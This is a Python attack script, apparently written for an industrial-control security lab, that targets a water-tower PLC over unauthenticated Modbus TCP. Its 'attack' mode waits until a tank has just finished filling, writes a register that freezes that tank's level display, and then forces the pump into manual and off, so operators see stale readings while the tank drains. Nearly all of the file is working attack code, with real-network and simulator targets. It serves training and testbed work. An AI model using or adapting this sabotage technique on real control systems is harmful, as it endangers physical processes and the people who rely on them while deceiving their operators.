"""The "vendor" attacker for scenarios 2 and 3. Run it on the vendor host (10.99.0.50).

Every step is an ordinary Modbus write (FC 6) to PLC-100: no password and no exploit, because
Modbus TCP has neither. The CLICK project password only guards the programming software.

  python vendor.py status            what the attacker can read: mode, pump, bands, alarms
  python vendor.py stop              scenario 2: MODE_REQUEST = MANUAL (2), then MANUAL_PUMP = 0
  python vendor.py freeze a|b        scenario 3 on its own: VENDOR_TEST = 1 (Tank A) or 2 (Tank B)
  python vendor.py attack [a|b]      scenarios 2 and 3 as one attack (recommended running order):
                                     wait until the tower has just finished a fill, freeze its
                                     display, then stop the pump. --now skips the wait

Defaults to the real PLC-100 (172.16.3.50:502); --sim uses the one-PC simulator (127.0.0.1:5020).
The vendor rule on EdgeRouter X #1 must be on for the real network (off by default).
The socket is closed at the end: a C2-01CPU serves only 3 Modbus TCP clients at once.
"""

from __future__ import annotations

import argparse
import sys
import time

from pymodbus.client import ModbusTcpClient

from tags import MW_BASE, PLC_PORT, Cmd, Status

REAL = ("172.16.3.50", 502)
SIM = ("127.0.0.1", PLC_PORT)
MODES = {0: "OFF", 1: "AUTO", 2: "MANUAL"}
PUMP = {0: "stopped", 1: "starting", 2: "running", 3: "tripped"}
BANDS = {0: "below 15 mm", 1: "15-45 mm", 2: "45-100 mm", 3: "100-115 mm", 4: "at HH"}


def log(msg: str):
    print(time.strftime("%H:%M:%S"), msg, flush=True)


class Plc:
    def __init__(self, host: str, port: int):
        self.c = ModbusTcpClient(host, port=port, timeout=3)
        if not self.c.connect():
            raise SystemExit(f"cannot reach PLC-100 at {host}:{port} (is the vendor rule on?)")
        self.where = f"{host}:{port}"

    def status(self) -> list[int]:
        rr = self.c.read_holding_registers(0, count=Status.SAFE_TO_LIFT + 1)
        if rr.isError():
            raise SystemExit(f"read failed: {rr}")
        return rr.registers

    def write(self, cmd: Cmd, value: int):
        hr = MW_BASE + cmd
        rr = self.c.write_register(hr, value)
        log(f"FC 6 write HR {hr} ({cmd.name}) = {value}" + ("  ERROR" if rr.isError() else ""))

    def close(self):
        self.c.close()


def show(st: list[int]):
    print(f"  mode {MODES.get(st[Status.MODE], st[Status.MODE])}, local {st[Status.LOCAL]}, "
          f"pump {PUMP.get(st[Status.PUMP_STATE], st[Status.PUMP_STATE])}, "
          f"filling {['none', 'A', 'B', 'both'][st[Status.FILL_TARGET] & 3]}")
    print(f"  Tank A {BANDS.get(st[Status.BAND_A])}, Tank B {BANDS.get(st[Status.BAND_B])}, "
          f"alarms1 0x{st[Status.ALARMS1] & 0xFFFF:04x}, alarms2 0x{st[Status.ALARMS2] & 0xFFFF:04x}")
    if st[Status.LOCAL]:
        print("  the station is in LOCAL: these writes will be put back")


def stop(p: Plc):
    p.write(Cmd.MODE_REQUEST, 2)
    p.write(Cmd.MANUAL_PUMP, 0)


def wait_for_end_of_fill(p: Plc, tank: str, limit_s: float):
    """Wait until the tower has just finished a fill (longest drain ahead), or limit_s passes
    and it is at least between its fill-start and fill-stop floats and not filling."""
    bit = 1 if tank == "a" else 2
    band_reg = Status.BAND_A if tank == "a" else Status.BAND_B
    log(f"waiting for Tank {tank.upper()} to finish a fill (up to {limit_s:.0f} s)")
    t0 = time.monotonic()
    was_filling = False
    while True:
        st = p.status()
        filling = bool(st[Status.FILL_TARGET] & bit)
        if was_filling and not filling and st[band_reg] >= 2:
            log("fill finished")
            return
        if time.monotonic() - t0 > limit_s and not filling and st[band_reg] == 2:
            log("no fill seen in time; tower is mid-band and draining")
            return
        was_filling = filling
        time.sleep(0.5)


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("action", choices=["status", "stop", "freeze", "attack"])
    ap.add_argument("tank", nargs="?", default="a", choices=["a", "b"])
    ap.add_argument("--sim", action="store_true", help="the one-PC simulator (127.0.0.1:5020)")
    ap.add_argument("--host", help="PLC-100 address (default 172.16.3.50, or 127.0.0.1 with --sim)")
    ap.add_argument("--port", type=int, help="Modbus port (default 502, or 5020 with --sim)")
    ap.add_argument("--now", action="store_true", help="attack: do not wait for the end of a fill")
    ap.add_argument("--wait", type=float, default=240, help="attack: longest wait for a fill, s")
    a = ap.parse_args(argv)
    host, port = SIM if a.sim else REAL
    p = Plc(a.host or host, a.port or port)
    try:
        if a.action == "status":
            log(f"PLC-100 at {p.where}")
            show(p.status())
        elif a.action == "stop":
            stop(p)
        elif a.action == "freeze":
            p.write(Cmd.VENDOR_TEST, 1 if a.tank == "a" else 2)
        elif a.action == "attack":
            if not a.now:
                wait_for_end_of_fill(p, a.tank, a.wait)
            p.write(Cmd.VENDOR_TEST, 1 if a.tank == "a" else 2)
            time.sleep(0.5)          # let the display freeze before anything changes
            stop(p)
        if a.action != "status":
            time.sleep(1.0)
            show(p.status())
    finally:
        p.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
